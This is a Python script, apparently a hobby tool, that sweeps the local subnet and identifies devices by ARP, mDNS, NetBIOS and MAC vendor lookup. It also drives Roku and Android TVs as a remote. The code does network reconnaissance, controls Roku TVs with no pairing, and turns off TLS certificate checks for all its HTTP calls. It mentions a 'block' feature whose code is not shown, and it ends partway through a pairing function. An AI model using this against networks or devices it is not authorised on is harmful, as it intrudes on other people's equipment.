#!/usr/bin/env python3
"""
netfuk - find the devices on your local network and identify them.

Run it:
    python3 netfuk.py            interactive app (scan, name devices, details, TV remote)
    python3 netfuk.py --cli      one-shot: print the device table and exit
    python3 netfuk.py --cli --label <MAC> "Name"      name a device from the shell
    python3 netfuk.py --cli --update-vendors          refresh the MAC vendor list
                                                (run under sudo for: block <device>)

Everything is in this one file: network scanning, name lookup (reverse DNS,
Bonjour/mDNS, NetBIOS), MAC-vendor lookup, the terminal UI, and the TV remote.
Pure standard library; built for macOS, also works on Linux.
"""

import argparse
import concurrent.futures as cf
import csv
import curses
import fcntl
import hashlib
import ipaddress
import json
import locale
import os
import platform
import random
import re
import select
import shlex
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request


# ==========================================================================
# NETWORK SCANNING, NAME & VENDOR LOOKUP  (was netscan.py)
# ==========================================================================

CONFIG_DIR = os.path.expanduser("~/.config/netscan")
LABELS_FILE = os.path.join(CONFIG_DIR, "labels.json")
VENDOR_FILE = os.path.join(CONFIG_DIR, "manuf.txt")
VENDOR_URL = "https://www.wireshark.org/download/automated/data/manuf"
IS_MAC = platform.system() == "Darwin"


# --------------------------------------------------------------------------
# Network discovery
# --------------------------------------------------------------------------

def run(cmd):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=10).stdout
    except (OSError, subprocess.TimeoutExpired):
        return ""


def local_network():
    """Return (interface, my_ip, my_mac, network, gateway_ip)."""
    if IS_MAC:
        route = run(["route", "-n", "get", "default"])
        iface = re.search(r"interface:\s*(\S+)", route)
        gw = re.search(r"gateway:\s*(\S+)", route)
        iface = iface.group(1) if iface else "en0"
        gw = gw.group(1) if gw else None
        cfg = run(["ifconfig", iface])
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+) netmask (0x[0-9a-f]+)", cfg)
        if not m:
            sys.exit(f"Could not find an IPv4 address on {iface}. Are you connected to a network?")
        ip = m.group(1)
        mask = str(ipaddress.IPv4Address(int(m.group(2), 16)))
        mac = re.search(r"ether ([0-9a-f:]+)", cfg)
        mac = mac.group(1) if mac else None
    else:  # Linux
        route = run(["ip", "route", "show", "default"])
        iface = re.search(r"dev (\S+)", route)
        gw = re.search(r"via (\S+)", route)
        iface = iface.group(1) if iface else "eth0"
        gw = gw.group(1) if gw else None
        cfg = run(["ip", "-4", "addr", "show", iface])
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", cfg)
        if not m:
            sys.exit(f"Could not find an IPv4 address on {iface}.")
        ip, mask = m.group(1), m.group(2)
        link = run(["ip", "link", "show", iface])
        mac = re.search(r"link/ether ([0-9a-f:]+)", link)
        mac = mac.group(1) if mac else None
    network = ipaddress.IPv4Network(f"{ip}/{mask}", strict=False)
    return iface, ip, normalize_mac(mac) if mac else None, network, gw


def ping(ip):
    """One ICMP echo. Even if the device ignores ping, the attempt forces the
    OS to ARP for it, which is what actually reveals the MAC address."""
    if IS_MAC:
        cmd = ["ping", "-c", "1", "-W", "600", "-q", ip]       # -W is ms on macOS
    else:
        cmd = ["ping", "-c", "1", "-W", "1", "-q", ip]         # -W is s on Linux
    try:
        return subprocess.run(cmd, stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL, timeout=3).returncode == 0
    except subprocess.TimeoutExpired:
        return False


def _stderr_progress(network, done, total):
    if sys.stderr.isatty():
        sys.stderr.write(f"\r  Sweeping {network}: {done}/{total}" if done < total else "\r" + " " * 60 + "\r")
        sys.stderr.flush()


def sweep(network, my_ip, progress=_stderr_progress):
    hosts = [str(h) for h in network.hosts() if str(h) != my_ip]
    alive = set()
    done = 0
    with cf.ThreadPoolExecutor(max_workers=128) as pool:
        futs = {pool.submit(ping, h): h for h in hosts}
        for f in cf.as_completed(futs):
            done += 1
            if f.result():
                alive.add(futs[f])
            if progress:
                progress(network, done, len(hosts))
    return alive


def normalize_mac(mac):
    parts = re.split(r"[:-]", mac.strip().lower())
    return ":".join(p.zfill(2) for p in parts)


def arp_table(iface, network):
    """Read the OS neighbour cache -> {ip: mac}."""
    table = {}
    if IS_MAC:
        out = run(["arp", "-an", "-i", iface])
        pattern = r"\((\d+\.\d+\.\d+\.\d+)\) at ([0-9a-f:]+) on"
    else:
        out = run(["ip", "neigh", "show", "dev", iface])
        pattern = r"^(\d+\.\d+\.\d+\.\d+) .*lladdr ([0-9a-f:]+)"
    for line in out.splitlines():
        m = re.search(pattern, line, re.I)
        if not m:
            continue
        ip, mac = m.group(1), normalize_mac(m.group(2))
        if mac in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
            continue
        try:
            addr = ipaddress.IPv4Address(ip)
        except ValueError:
            continue
        if addr in network and addr != network.broadcast_address and not addr.is_multicast:
            table[ip] = mac
    return table


# --------------------------------------------------------------------------
# Name resolution: reverse DNS, mDNS (Bonjour), NetBIOS
# --------------------------------------------------------------------------

def clean_name(name):
    if not name:
        return None
    name = name.rstrip(".")
    for suffix in (".local", ".lan", ".home", ".localdomain", ".home.arpa", ".router"):
        if name.lower().endswith(suffix):
            name = name[: -len(suffix)]
    return name or None


def reverse_dns(ip):
    try:
        name = socket.gethostbyaddr(ip)[0]
    except (socket.herror, socket.gaierror, OSError):
        return None
    if name == ip or name.endswith(".in-addr.arpa"):
        return None
    return clean_name(name)


def _dns_name(data, off):
    """Decode a (possibly compressed) DNS name. Returns (name, next_offset)."""
    labels, jumped, end = [], False, off
    for _ in range(128):
        length = data[off]
        if length == 0:
            off += 1
            break
        if length & 0xC0 == 0xC0:
            ptr = ((length & 0x3F) << 8) | data[off + 1]
            if not jumped:
                end = off + 2
            jumped, off = True, ptr
            continue
        off += 1
        labels.append(data[off:off + length].decode("utf-8", "replace"))
        off += length
    return ".".join(labels), (end if jumped else off)


def _ptr_query(ip):
    rev = ".".join(reversed(ip.split("."))) + ".in-addr.arpa"
    qname = b"".join(bytes([len(p)]) + p.encode() for p in rev.split(".")) + b"\x00"
    header = struct.pack(">HHHHHH", random.randint(0, 0xFFFF), 0, 1, 0, 0, 0)
    return header + qname + struct.pack(">HH", 12, 1)  # PTR, IN


def mdns_names(ips, timeout=2.5):
    """Ask Bonjour/mDNS for each IP's hostname (iPhones, Macs, printers,
    Chromecasts, smart speakers, etc. usually answer)."""
    results = {}
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
    def send(targets):
        for ip in targets:
            pkt = _ptr_query(ip)
            for dest in (("224.0.0.251", 5353), (ip, 5353)):
                try:
                    sock.sendto(pkt, dest)
                except OSError:
                    pass
    try:
        send(ips)
        retried = False
        deadline = time.time() + timeout
        while time.time() < deadline:
            if not retried and time.time() > deadline - timeout / 2:
                send([ip for ip in ips if ip not in results])  # second chance for slow responders
                retried = True
            r, _, _ = select.select([sock], [], [], 0.1)
            if not r:
                continue
            try:
                data, _ = sock.recvfrom(9000)
                _parse_mdns(data, results)
            except (OSError, IndexError, struct.error):
                continue
    finally:
        sock.close()
    return {ip: results[ip] for ip in ips if ip in results}


def _parse_mdns(data, results):
    qd, an, ns, ar = struct.unpack(">HHHH", data[4:12])
    off = 12
    for _ in range(qd):
        _, off = _dns_name(data, off)
        off += 4
    for _ in range(an + ns + ar):
        name, off = _dns_name(data, off)
        rtype, _, _, rdlen = struct.unpack(">HHIH", data[off:off + 10])
        off += 10
        if rtype == 12 and name.endswith(".in-addr.arpa"):
            target, _ = _dns_name(data, off)
            octets = name[: -len(".in-addr.arpa")].split(".")
            if len(octets) == 4:
                results[".".join(reversed(octets))] = clean_name(target)
        off += rdlen


def netbios_names(ips, timeout=1.5):
    """NetBIOS node-status query: Windows PCs, NAS boxes, Samba devices."""
    results = {}
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    # "*" encoded in NetBIOS first-level encoding, type NBSTAT (0x21)
    qname = b"\x20" + b"CK" + b"A" * 30 + b"\x00"
    try:
        for ip in ips:
            pkt = struct.pack(">HHHHHH", random.randint(0, 0xFFFF), 0, 1, 0, 0, 0)
            pkt += qname + struct.pack(">HH", 0x21, 1)
            try:
                sock.sendto(pkt, (ip, 137))
            except OSError:
                pass
        deadline = time.time() + timeout
        while time.time() < deadline:
            r, _, _ = select.select([sock], [], [], max(0, deadline - time.time()))
            if not r:
                break
            try:
                data, (src, _) = sock.recvfrom(4096)
                off = 12 + 34 + 2 + 2 + 4 + 2  # header, name, type, class, ttl, rdlen
                count = data[off]
                off += 1
                for i in range(count):
                    entry = data[off + i * 18: off + i * 18 + 18]
                    name = entry[:15].decode("ascii", "replace").strip()
                    suffix, flags = entry[15], struct.unpack(">H", entry[16:18])[0]
                    if suffix == 0x00 and not flags & 0x8000:  # unique workstation name
                        results[src] = name
                        break
            except (OSError, IndexError, struct.error):
                continue
    finally:
        sock.close()
    return results


# --------------------------------------------------------------------------
# MAC vendor lookup
# --------------------------------------------------------------------------

def _log_stderr(msg):
    print(msg, file=sys.stderr)


def update_vendor_db(quiet=False):
    os.makedirs(CONFIG_DIR, exist_ok=True)
    if not quiet:
        print("Downloading MAC vendor database (Wireshark manuf)...", file=sys.stderr)
    req = urllib.request.Request(VENDOR_URL, headers={"User-Agent": "netscan/1.0"})
    with urllib.request.urlopen(req, timeout=20) as resp:
        data = resp.read()
    with open(VENDOR_FILE, "wb") as f:
        f.write(data)
    if not quiet:
        print(f"Saved to {VENDOR_FILE}", file=sys.stderr)


_VENDOR_CACHE = None


def load_vendors(log=_log_stderr):
    """Return list of (prefix_bits, {prefix_int: vendor}) longest-first."""
    global _VENDOR_CACHE
    if _VENDOR_CACHE is not None:
        return _VENDOR_CACHE
    if not os.path.exists(VENDOR_FILE):
        try:
            log("Downloading MAC vendor database...")
            update_vendor_db(quiet=True)
        except Exception as e:
            log(f"Vendor lookup unavailable: {e}")
            return []
    tables = {}
    with open(VENDOR_FILE, encoding="utf-8", errors="replace") as f:
        for line in f:
            if not line.strip() or line.startswith("#"):
                continue
            parts = [p.strip() for p in line.split("\t")]
            if len(parts) < 2:
                continue
            prefix, short = parts[0], parts[1]
            vendor = parts[2] if len(parts) > 2 and parts[2] else short
            bits = 24
            if "/" in prefix:
                prefix, b = prefix.split("/")
                bits = int(b)
            hexstr = prefix.replace(":", "").replace("-", "")[:12]
            if not hexstr or not re.fullmatch(r"[0-9A-Fa-f]+", hexstr):
                continue
            value = int(hexstr, 16) << (48 - len(hexstr) * 4)
            value >>= (48 - bits)
            tables.setdefault(bits, {})[value] = vendor
    _VENDOR_CACHE = sorted(tables.items(), reverse=True)
    return _VENDOR_CACHE


def vendor_for(mac, vendors):
    first = int(mac[:2], 16)
    if first & 0x02:
        return "(private / randomized MAC)"
    macint = int(mac.replace(":", ""), 16)
    for bits, table in vendors:
        v = table.get(macint >> (48 - bits))
        if v:
            return v
    return ""


# --------------------------------------------------------------------------
# Labels you assign yourself
# --------------------------------------------------------------------------

def load_labels():
    try:
        with open(LABELS_FILE) as f:
            return {normalize_mac(k): v for k, v in json.load(f).items()}
    except (OSError, ValueError):
        return {}


def save_label(mac, name):
    labels = load_labels()
    mac = normalize_mac(mac)
    if name:
        labels[mac] = name
    else:
        labels.pop(mac, None)
    os.makedirs(CONFIG_DIR, exist_ok=True)
    with open(LABELS_FILE, "w") as f:
        json.dump(labels, f, indent=2, sort_keys=True)
    print(f"{'Labelled' if name else 'Removed label for'} {mac}" + (f" as \"{name}\"" if name else ""))


# --------------------------------------------------------------------------
# Main
# --------------------------------------------------------------------------

def scan(subnet=None, resolve=True, log=_log_stderr, progress=_stderr_progress):
    iface, my_ip, my_mac, network, gateway = local_network()
    if subnet:
        network = ipaddress.IPv4Network(subnet, strict=False)
    elif network.num_addresses > 1024:
        # Huge networks take forever to sweep; default to the /24 around us.
        network = ipaddress.IPv4Network(f"{my_ip}/24", strict=False)

    log(f"Scanning {network} on {iface} (you are {my_ip})...")
    responded = sweep(network, my_ip, progress)
    time.sleep(0.5)
    table = arp_table(iface, network)
    if my_mac:
        table[my_ip] = my_mac

    ips = sorted(table, key=lambda ip: ipaddress.IPv4Address(ip))
    others = [ip for ip in ips if ip != my_ip]

    mdns, nbns, rdns = {}, {}, {}
    if resolve and ips:
        log(f"Found {len(ips)} devices, looking up names...")
        with cf.ThreadPoolExecutor(max_workers=64) as pool:
            f_mdns = pool.submit(mdns_names, others)
            f_nbns = pool.submit(netbios_names, others)
            rdns_futs = {pool.submit(reverse_dns, ip): ip for ip in ips}
            for f in cf.as_completed(rdns_futs, timeout=15):
                if f.result():
                    rdns[rdns_futs[f]] = f.result()
            mdns, nbns = f_mdns.result(), f_nbns.result()

    vendors = load_vendors(log)
    labels = load_labels()
    devices = []
    for ip in ips:
        mac = table[ip]
        name = mdns.get(ip) or nbns.get(ip) or rdns.get(ip)
        if ip == my_ip:
            name = name or socket.gethostname().split(".")[0]
        notes = []
        if ip == my_ip:
            notes.append("this computer")
        if ip == gateway:
            notes.append("router")
        if ip not in responded and ip != my_ip:
            notes.append("no ping")
        devices.append({
            "ip": ip,
            "mac": mac,
            "label": labels.get(mac),
            "hostname": name,
            "vendor": vendor_for(mac, vendors),
            "notes": notes,
            "names": {"mdns": mdns.get(ip), "netbios": nbns.get(ip), "dns": rdns.get(ip)},
            "responded": ip in responded or ip == my_ip,
            "is_self": ip == my_ip,
            "is_router": ip == gateway,
        })
    return network, devices


def print_table(network, devices):
    rows = [("IP ADDRESS", "MAC ADDRESS", "NAME", "VENDOR", "NOTES")]
    for d in devices:
        name = d["label"] or d["hostname"] or "-"
        if d["label"] and d["hostname"] and d["hostname"] != d["label"]:
            name = f"{d['label']} ({d['hostname']})"
        rows.append((d["ip"], d["mac"], name, d["vendor"] or "-", ", ".join(d["notes"])))
    widths = [min(max(len(r[i]) for r in rows), cap) for i, cap in enumerate((15, 17, 40, 36, 30))]
    color = sys.stdout.isatty()
    for n, row in enumerate(rows):
        cells = [c if len(c) <= w else c[: w - 1] + "…" for c, w in zip(row, widths)]
        line = "  ".join(c.ljust(w) for c, w in zip(cells, widths)).rstrip()
        if color and n == 0:
            line = f"\033[1m{line}\033[0m"
        print(line)
    print(f"\n{len(devices)} devices on {network}.", end="")
    unnamed = sum(1 for d in devices if not (d["label"] or d["hostname"]))
    if unnamed:
        print(f" {unnamed} without a name — tag them with: netfuk.py --cli --label <MAC> \"Name\"", end="")
    print()


def cli_main():
    p = argparse.ArgumentParser(description="List devices on your local network.")
    p.add_argument("--subnet", help="subnet to scan, e.g. 192.168.1.0/24 (default: your network)")
    p.add_argument("--json", action="store_true", help="output JSON")
    p.add_argument("--no-names", action="store_true", help="skip hostname lookups (faster)")
    p.add_argument("--label", nargs=2, metavar=("MAC", "NAME"),
                   help='give a device a friendly name (use "" to remove)')
    p.add_argument("--update-vendors", action="store_true", help="re-download the MAC vendor database")
    args = p.parse_args()

    if args.label:
        save_label(*args.label)
        return
    if args.update_vendors:
        update_vendor_db()
        return

    network, devices = scan(args.subnet, resolve=not args.no_names)
    if args.json:
        print(json.dumps(devices, indent=2))
    else:
        print_table(network, devices)

# ==========================================================================
# TV REMOTE  (was ports.py)
# ==========================================================================



def insecure_ctx():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def http(url, data=None, method=None, timeout=4):
    req = urllib.request.Request(url, data=data, method=method, headers={"User-Agent": "netfuk"})
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=insecure_ctx()) as r:
            return r.status, r.read(200000)
    except urllib.error.HTTPError as e:
        return e.code, b""


# --------------------------------------------------------------------------
# Session: a running interaction with its own on-screen log
# --------------------------------------------------------------------------

class Session:
    mode = "keys"          # remotes read key presses; a pairing prompt switches to "line"
    name = "session"

    def __init__(self, app, dev, port):
        self.app, self.dev, self.port, self.ip = app, dev, port, dev["ip"]
        self.lines = []
        self.prompt = ""
        self.closed = False

    @property
    def title(self):
        return f"{self.name} - {self.app.ref(self.dev)} ({self.ip})"

    def log(self, text="", kind="info"):
        for part in str(text).split("\n"):
            self.lines.append((part, kind))
        del self.lines[:-3000]

    def run_bg(self, fn, *args):
        def wrapper():
            try:
                fn(*args)
            except Exception as e:          # keep the UI alive whatever a device does
                self.log(f"error: {e}", "error")
        t = threading.Thread(target=wrapper, daemon=True)
        t.start()
        return t

    def start(self):
        pass

    def on_key(self, k):
        return False

    def on_line(self, text):
        pass

    def panel(self):
        return []

    def hints(self):
        return []

    def close(self):
        self.closed = True


# --------------------------------------------------------------------------
# Shared remote key map and on-screen help
# --------------------------------------------------------------------------

# key -> (label, android keycode, roku key name)
REMOTE_KEYS = {
    curses.KEY_UP: ("UP", 19, "Up"), curses.KEY_DOWN: ("DOWN", 20, "Down"),
    curses.KEY_LEFT: ("LEFT", 21, "Left"), curses.KEY_RIGHT: ("RIGHT", 22, "Right"),
    "\n": ("OK", 23, "Select"), "\r": ("OK", 23, "Select"), curses.KEY_ENTER: ("OK", 23, "Select"),
    curses.KEY_BACKSPACE: ("BACK", 4, "Back"), "\x7f": ("BACK", 4, "Back"), "b": ("BACK", 4, "Back"),
    "h": ("HOME", 3, "Home"), "+": ("VOLUME UP", 24, "VolumeUp"), "=": ("VOLUME UP", 24, "VolumeUp"),
    "-": ("VOLUME DOWN", 25, "VolumeDown"), "m": ("MUTE", 164, "VolumeMute"),
    "p": ("POWER", 26, "Power"), " ": ("PLAY/PAUSE", 85, "Play"),
    ",": ("REWIND", 89, "Rev"), ".": ("FAST FORWARD", 90, "Fwd"),
    "n": ("NEXT", 87, None), "v": ("PREVIOUS", 88, "InstantReplay"),
    "s": ("SETTINGS", 176, None), "i": ("INPUT", 178, None), "g": ("GUIDE / INFO", 172, "Info"),
    "c": ("CHANNEL UP", 166, "ChannelUp"), "x": ("CHANNEL DOWN", 167, "ChannelDown"),
}
APP_LINKS = {"y": ("YouTube", "https://www.youtube.com", 837),
             "f": ("Netflix", "https://www.netflix.com/title", 12)}

REMOTE_PANEL = [
    "              [ Up ]                    h  Home         b / Backspace  Back",
    "      [ Left ] [ OK ] [ Right ]         +  Volume up    -  Volume down     m  Mute",
    "             [ Down ]                   p  Power        Space  Play/Pause  , .  Rewind / FF",
    "   (arrows move, Enter = OK)            n v  Next/Prev  c x  Channel +/-   g  Guide/Info",
    "                                        s  Settings     i  Input           y  YouTube   f  Netflix",
]


class RemoteBase(Session):
    def __init__(self, app, dev, port):
        super().__init__(app, dev, port)
        self.ready = False
        self.last = ""
        self.state = ""
        self.prompt = "press keys to control the TV (see panel) - Esc to close"

    def panel(self):
        top = [(f"Status: {self.state}" + (f"     last key: {self.last}" if self.last else ""),
                "good" if self.ready else "warn"), ("", "info")]
        return top + [(l, "cmd" if self.ready else "dim") for l in REMOTE_PANEL] + [("", "info")]

    def on_key(self, k):
        if k in REMOTE_KEYS or k in APP_LINKS:
            if not self.ready:
                self.app.msg("Remote not connected yet.", "warn")
                return True
            if k in APP_LINKS:
                label, link, roku_id = APP_LINKS[k]
                self.last = f"launch {label}"
                self.run_bg(self.launch, link, roku_id)
            else:
                label, akey, rkey = REMOTE_KEYS[k]
                self.last = label
                self.run_bg(self.press, akey, rkey)
            return True
        return False

    def hints(self):
        return ["arrows/Enter", "h home", "b back", "+/- volume", "p power", "space play", "y YouTube"]


# --------------------------------------------------------------------------
# Roku (no pairing)
# --------------------------------------------------------------------------

class RokuRemote(RemoteBase):
    name = "roku remote"

    def start(self):
        self.state = "connecting..."
        self.run_bg(self._info)

    def _info(self):
        try:
            status, body = http(f"http://{self.ip}:8060/query/device-info")
        except Exception as e:
            self.state = f"couldn't connect: {e}"
            self.log(f"{self.state}. Is this really a Roku?", "error")
            return
        text = body.decode("utf-8", "replace")
        name = re.search(r"<friendly-device-name>(.*?)<", text) or re.search(r"<user-device-name>(.*?)<", text)
        self.ready = status == 200
        self.state = f"connected to {name.group(1) if name else 'Roku'}" if self.ready else f"HTTP {status}"
        self.log(self.state, "good" if self.ready else "error")

    def press(self, akey, rkey):
        if not rkey:
            self.log(f"{self.last}: not available on Roku", "warn")
            return
        status, _ = http(f"http://{self.ip}:8060/keypress/{rkey}", data=b"", method="POST")
        self.log(f"sent {self.last}" + ("" if status == 200 else f" (HTTP {status})"),
                 "dim" if status == 200 else "warn")

    def launch(self, link, roku_id):
        status, _ = http(f"http://{self.ip}:8060/launch/{roku_id}", data=b"", method="POST")
        self.log(f"{self.last}: HTTP {status}", "dim" if status in (200, 204) else "warn")


# --------------------------------------------------------------------------
# Android TV Remote protocol v2 (what Google's TV remote app uses)
#   6467: TLS pairing - the TV shows a 6-character code, we prove we saw it
#   6466: TLS remote control, protobuf messages, client cert identifies us
# --------------------------------------------------------------------------

def pb_varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def pb_int(field, value):
    return pb_varint(field << 3) + pb_varint(value)


def pb_bytes(field, value):
    if isinstance(value, str):
        value = value.encode()
    return pb_varint((field << 3) | 2) + pb_varint(len(value)) + value


def _read_varint(buf, i):
    shift = result = 0
    while True:
        b = buf[i]
        i += 1
        result |= (b & 0x7F) << shift
        if not b & 0x80:
            return result, i
        shift += 7


def pb_parse(buf):
    """Minimal protobuf decoder -> {field: [values]} (ints or raw bytes)."""
    out, i = {}, 0
    while i < len(buf):
        key, i = _read_varint(buf, i)
        field, wtype = key >> 3, key & 7
        if wtype == 0:
            val, i = _read_varint(buf, i)
        elif wtype == 2:
            ln, i = _read_varint(buf, i)
            val, i = buf[i:i + ln], i + ln
        elif wtype == 5:
            val, i = buf[i:i + 4], i + 4
        elif wtype == 1:
            val, i = buf[i:i + 8], i + 8
        else:
            break
        out.setdefault(field, []).append(val)
    return out


def pb_get(msg, *path):
    """Follow nested fields, e.g. pb_get(m, 50, 7) -> value, or None."""
    try:
        cur = pb_parse(msg) if isinstance(msg, (bytes, bytearray)) else msg
        for i, f in enumerate(path):
            if not isinstance(cur, dict) or f not in cur:
                return None
            val = cur[f][0]
            if i == len(path) - 1:
                return val
            if not isinstance(val, (bytes, bytearray)):
                return None
            cur = pb_parse(val)
    except (IndexError, ValueError):
        return None


class FramedTLS:
    """TLS socket carrying varint-length-prefixed protobuf messages."""

    def __init__(self, ip, port, cert, key, timeout=6):
        ctx = insecure_ctx()
        ctx.load_cert_chain(cert, key)
        raw = socket.create_connection((ip, port), timeout=timeout)
        self.sock = ctx.wrap_socket(raw)
        self.buf = b""
        self.wlock = threading.Lock()

    def send(self, msg):
        with self.wlock:
            self.sock.sendall(pb_varint(len(msg)) + msg)

    def _fill(self, n):
        while len(self.buf) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise ConnectionError("connection closed by the TV")
            self.buf += chunk

    def recv(self):
        i = 0
        while True:
            self._fill(i + 1)
            if not self.buf[i] & 0x80:
                break
            i += 1
        ln, start = _read_varint(self.buf, 0)
        self._fill(start + ln)
        msg, self.buf = self.buf[start:start + ln], self.buf[start + ln:]
        return msg

    def peer_cert_der(self):
        return self.sock.getpeercert(binary_form=True)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def ensure_client_cert():
    """Create (once) the certificate that identifies netfuk to TVs."""
    cert = os.path.join(CONFIG_DIR, "atv_cert.pem")
    key = os.path.join(CONFIG_DIR, "atv_key.pem")
    if not (os.path.exists(cert) and os.path.exists(key)):
        os.makedirs(CONFIG_DIR, exist_ok=True)
        r = subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "3650",
                            "-keyout", key, "-out", cert, "-subj", "/CN=netfuk remote"],
                           capture_output=True, text=True, timeout=60)
        if r.returncode != 0:
            raise RuntimeError("openssl couldn't create a certificate: " + r.stderr.strip()[:200])
        os.chmod(key, 0o600)
    return cert, key


def rsa_numbers(cert_bytes, der=False):
    """(modulus, exponent) of a certificate's RSA public key, via openssl."""
    args = ["openssl", "x509", "-noout", "-text"] + (["-inform", "DER"] if der else [])
    text = subprocess.run(args, input=cert_bytes, capture_output=True, timeout=20).stdout.decode("utf-8", "replace")
    mod_args = ["openssl", "x509", "-noout", "-modulus"] + (["-inform", "DER"] if der else [])
    mod_out = subprocess.run(mod_args, input=cert_bytes, capture_output=True, timeout=20).stdout.decode()
    mod = re.search(r"Modulus=([0-9A-Fa-f]+)", mod_out)
    exp = re.search(r"Exponent:\s*(\d+)", text)
    if not mod or not exp:
        raise RuntimeError("couldn't read the RSA key from a certificate")
    return int(mod.group(1), 16), int(exp.group(1))


def _hexbytes(n, lead_zero=False):
    h = f"{n:X}"
    if lead_zero:
        h = "0" + h
    if len(h) % 2:
        h = "0" + h
    return bytes.fromhex(h)


# OuterMessage fields (pairing)
P_REQUEST, P_REQUEST_ACK, P_OPTIONS, P_CONFIG, P_CONFIG_ACK, P_SECRET, P_SECRET_ACK = 10, 11, 20, 30, 31, 40, 41
HEX_ENCODING = pb_int(1, 3) + pb_int(2, 6)     # hexadecimal, 6 symbols
ROLE_INPUT = 1


def polo(field, payload):
    return pb_int(1, 2) + pb_int(2, 200) + pb_bytes(field, payload)


class AndroidTVRemote(RemoteBase):
    name = "android tv remote"

    def __init__(self, app, dev, port):
        super().__init__(app, dev, 6466)
        self.conn = None
        self.pairing = None

    def start(self):
        self.state = "connecting..."
        self.run_bg(self.connect)

    # ---- remote channel (6466) ----
    def connect(self, after_pairing=False):
        try:
            cert, key = ensure_client_cert()
        except Exception as e:
            self.state = f"can't create a certificate: {e}"
            self.log(self.state, "error")
            return
        try:
            conn = FramedTLS(self.ip, 6466, cert, key)
            conn.sock.settimeout(4)
            first = conn.recv()          # an unpaired client is dropped right here
        except (ssl.SSLError, ConnectionError, socket.timeout, OSError) as e:
            if after_pairing:
                self.state = f"couldn't connect after pairing: {e}"
                self.log(self.state, "error")
                return
            self.log(f"The TV doesn't know netfuk yet ({type(e).__name__}). Starting pairing...", "warn")
            try:
                return self.start_pairing()
            except Exception as e2:
                self.state = f"pairing failed: {e2}"
                self.log(self.state, "error")
                return
        conn.sock.settimeout(None)
        self.conn = conn
        self.log("Connected to the remote service.", "good")
        self.handle(first)
        while not self.closed:
            try:
                msg = conn.recv()
            except (OSError, ConnectionError) as e:
                if not self.closed:
                    self.ready = False
                    self.state = f"disconnected: {e}"
                    self.log(self.state + "  (Esc, then open the remote again)", "error")
                return
            self.handle(msg)

    def handle(self, data):
        m = pb_parse(data)
        if 1 in m:   # remote_configure: TV introduces itself, we answer with ours
            info = pb_parse(pb_get(m, 1, 2) or b"")
            model = (info.get(1) or [b""])[0].decode("utf-8", "replace")
            vendor = (info.get(2) or [b""])[0].decode("utf-8", "replace")
            if model or vendor:
                self.log(f"TV says it is: {vendor} {model}".strip(), "good")
            devinfo = (pb_bytes(1, "netfuk") + pb_bytes(2, "netfuk") + pb_int(3, 1) + pb_bytes(4, "1")
                       + pb_bytes(5, "atvremote") + pb_bytes(6, "1.0.0"))
            self.conn.send(pb_bytes(1, pb_int(1, 622) + pb_bytes(2, devinfo)))
        if 2 in m:   # remote_set_active
            self.conn.send(pb_bytes(2, pb_int(1, 622)))
            self.ready = True
            self.state = "connected - ready"
            self.log("Remote is active. Press keys!", "good")
        if 8 in m:   # ping -> pong
            self.conn.send(pb_bytes(9, pb_int(1, pb_get(m, 8, 1) or 0)))
        if 50 in m:  # volume level
            lvl, mx, muted = pb_get(m, 50, 7), pb_get(m, 50, 6), pb_get(m, 50, 8)
            if lvl is not None:
                self.state = f"connected - volume {lvl}/{mx or '?'}{' (muted)' if muted else ''}"

    def press(self, akey, rkey):
        self.conn.send(pb_bytes(10, pb_int(1, akey) + pb_int(2, 3)))   # direction SHORT
        self.log(f"sent {self.last}", "dim")

    def launch(self, link, roku_id):
        self.conn.send(pb_bytes(90, pb_bytes(1, link)))
        self.log(f"asked the TV to open {link}", "dim")

    # ---- pairing channel (6467) ----
    def start_pairing(self):
        cert, key = ensure_client_cert()
        self.state = "pairing..."
        conn = FramedTLS(self.ip, 6467, cert, key)
        self.pairing = conn

        def step(field, payload, expect):
            conn.send(polo(field, payload))
            reply = pb_parse(conn.recv())
            if (reply.get(2) or [0])[0] != 200:
                raise RuntimeError(f"TV rejected a pairing step (status {(reply.get(2) or ['?'])[0]})")
            if expect not in reply:
                raise RuntimeError(f"unexpected pairing reply (fields {sorted(reply)})")
            return reply

        step(P_REQUEST, pb_bytes(1, "atvremote") + pb_bytes(2, "netfuk"), P_REQUEST_ACK)
        step(P_OPTIONS, pb_bytes(1, HEX_ENCODING) + pb_int(3, ROLE_INPUT), P_OPTIONS)
        step(P_CONFIG, pb_bytes(1, HEX_ENCODING) + pb_int(2, ROLE_INPUT), P_CONFIG_ACK)
        self.mode = "line"
        self.state = "waiting for the code on your TV"
        self.prompt = "type the 6-character code shown on the TV, then Enter"
        self.log("")
        self.log("A pairing code is now showing on the TV. Type it below and press Enter.", "good")
        self.app.msg("Type the code shown on your TV.", "good")

    def on_line(self, text):
        if not self.pairing:
            return
        code = re.sub(r"\s", "", text).upper()
        if not re.fullmatch(r"[0-9A-F]{6}", code):
            self.log("The code is 6 characters, 0-9 and A-F.", "warn")
            return
        self.run_bg(self.finish_pairing, code)

    def finish_pairing(self, code):
        cert, _ = ensure_client_cert()
        with open(cert, "rb") as f:
            cn, ce = rsa_numbers(f.read())
        sn, se = rsa_numbers(self.pairing.peer_cert_der(), der=True)
        h = hashlib.sha256()
        for part in (_hexbytes(cn), _hexbytes(ce, lead_zero=True), _hexbytes(sn), _hexbytes(se, lead_zero=True),
                     bytes.fromhex(code[2:])):
            h.update(part)
        digest = h.digest()
        if digest[0] != int(code[:2], 16):
            self.log("That code doesn't match. Check it and type it again.", "error")
            return
